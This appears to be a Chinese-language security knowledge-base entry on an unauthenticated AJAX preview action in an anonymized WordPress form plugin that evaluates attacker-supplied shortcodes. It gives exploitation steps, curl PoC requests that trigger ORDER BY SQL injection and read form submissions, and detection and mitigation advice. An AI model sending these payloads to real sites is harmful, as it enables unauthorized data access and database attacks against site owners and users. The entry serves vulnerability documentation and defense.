---
id: web-generic-auth-wordpress-form-plugin-unauth-preview-shortcode-eval
title: 某 WordPress 表单插件 AJAX 预览动作未鉴权评估任意简码：POST admin-ajax.php action=frm_forms_preview 的 after_html/before_html 进入 do_shortcode，可触发其它插件短代码的服务端代码执行或数据读取
type: scenario
domain: web
path: web/generic/auth
technique: unauth-ajax-preview-shortcode-evaluation
tags:
- web
- wordpress
- plugin
- auth-bypass
- ajax
- shortcode
- nopriv
- unauthenticated
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: 2.05.02/2.05.03 修复（原文标记，未给受影响区间）
verification:
  verified_by: verifier-V1498
  verified_at: '2026-12-22T01:42:56+08:00'
  notes: 已对照译文全文核对：未授权预览动作 frm_forms_preview（admin-ajax.php，after_html/before_html 进入简码评估）、修复版本 2.05.02/2.05.03、下游 display-frm-data 盲注与 formresults 读记录、短代码增强插件短代码可执行服务端代码均与原文一致；品牌已匿名化为「某 WordPress 表单插件」「某短代码增强插件」。affected_versions 按原文修复版本标记设置（2.05.02/2.05.03，未给受影响区间）。dedup 除自身精确命中外均为 related，无同链重复。未复现 PoC。
url: /docs/web/generic/auth/web-generic-auth-wordpress-form-plugin-unauth-preview-shortcode-eval/
draft: false
kb_aliases:
- frm_forms_preview 未授权预览
- after_html before_html 简码执行
- 未登录 do_shortcode
- WordPress 简码 未授权评估
- admin-ajax 预览短代码
---

## 一句话结论

某 WordPress 表单插件注册了无需登录即可调用的 AJAX 预览动作 `frm_forms_preview`，其 `after_html`/`before_html` 参数会作为表单预览 HTML 的一部分被评估（do_shortcode）：任何未认证访客 POST `admin-ajax.php` 带 `action=frm_forms_preview&after_html=[任意简码]` 就能让站点执行任意已安装插件/主题的短代码——原文据此实测同插件 `[display-frm-data]` 的 ORDER BY 盲注与 `[formresults]` 读表单记录，并指出部分短代码增强插件的短代码本身可执行服务端代码。

## 原理

- WordPress 通过 `admin-ajax.php` 分发 AJAX 动作，插件可用 `wp_ajax_nopriv_<action>` 开放未登录调用。该表单插件的预览动作对未认证请求开放，且不做 nonce/权限校验。
- 预览动作用请求里的 `after_html`/`before_html` 生成表单预览 HTML；原文：“这些参数中的 WordPress 简码标记会得到评估”——即用户内容走了 do_shortcode 流程。
- 正常情况下非认证用户不应能评估简码（“简码一般来说是比较敏感的”）：简码可读数据库、渲染任意数据，部分插件短代码甚至能直接执行服务端代码（原文点名某短代码增强插件）。未授权评估等于把站内全部短代码暴露成未登录可控入口。
- 同文实证的下游危害：`[display-frm-data id=… order=…]` 进 ORDER BY 产生 SQL 盲注；`[formresults id=…]` 返回该表单全部提交记录。
- 为什么成立：预览接口把“渲染表单”的便利接口暴露给未登录者，又把用户可控 HTML 送去解析简码，权限边界在 do_shortcode 处失效。

## 触发条件

- 站点启用该 WordPress 表单插件（原文称漏洞在 2.05.02 / 2.05.03 修复）。
- `/wp-admin/admin-ajax.php` 可访问（默认）。
- 预览 action 对未登录开放且 after_html/before_html 未过滤简码。

## 利用步骤

1. POST `https://<target>/wp-admin/admin-ajax.php`，`action=frm_forms_preview`，带 `after_html=[任意简码]`（或 `before_html`）。
2. 看响应（预览 HTML）里的简码输出，确认哪些插件短代码可用。
3. 选用有危害的简码：读数据的 `[formresults id=N]`、可注入的 `[display-frm-data ... order=...]`、或其它插件中能执行服务端代码的短代码。
4. 全程无需登录。

## PoC

```bash
# 通用：评估任意简码
curl -s -i 'https://target.site/wp-admin/admin-ajax.php' \
    --data 'action=frm_forms_preview&after_html=any html here and [any_shortcode]...'

# 实例：经简码触发 SQL 报错（order 进 ORDER BY）
curl -s -i 'https://target.site/wp-admin/admin-ajax.php' \
    --data 'action=frm_forms_preview&after_html=[display-frm-data id=123 order_by=id limit=1 order=zzz]'

# 实例：读表单提交记录
curl 'https://target.site/wp-admin/admin-ajax.php' \
    --data 'action=frm_forms_preview&after_html=[formresults id=123]'
```

## 变体与关联

- 同插件的下游利用：[[web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind]]（order 属性 ORDER BY 盲注）、[[web-generic-auth-wordpress-form-plugin-formresults-unauth-record-read]]（formresults 未授权读记录）、[[web-generic-xss-wordpress-form-preview-entry-key-filter-bypass-post-xss]]（预览参数反射型 XSS）、[[web-generic-xss-wordpress-form-record-wp-kses-id-class-dom-chain-admin-preview]]（表单记录存储型 XSS 后台链）。
- 同类 WordPress 未授权 AJAX / 权限校验缺失：[[web-generic-auth-wordpress-is-admin-nopriv-ajax-csv-import]]、[[web-generic-auth-wordpress-is-admin-misuse-subscriber-ajax-zip-rce]]、[[web-generic-auth-wordpress-rankmath-updatemeta-unauth-metadata-escalation]]。
- 泛化：只要 AJAX/预览/渲染接口对 `wp_ajax_nopriv_` 开放且把用户 HTML 交给 do_shortcode，就可用同类方式借其它插件短代码放大危害。

## 检测与防御

- 检测：未登录请求 POST `admin-ajax.php` 且 `action=frm_forms_preview`；`after_html`/`before_html` 含 `[...]` 简码标记（如 display-frm-data、formresults）；预览接口被未认证来源高频调用；随后 SQL 报错或敏感记录响应。
- 防御：预览 action 不要挂 `wp_ajax_nopriv_`，或强制 nonce + 权限校验；对 after_html/before_html 先 `strip_shortcodes`（或转义 `[` `]`），禁止在未授权语境 do_shortcode；升级插件至修复版本（原文：2.05.02/2.05.03）。
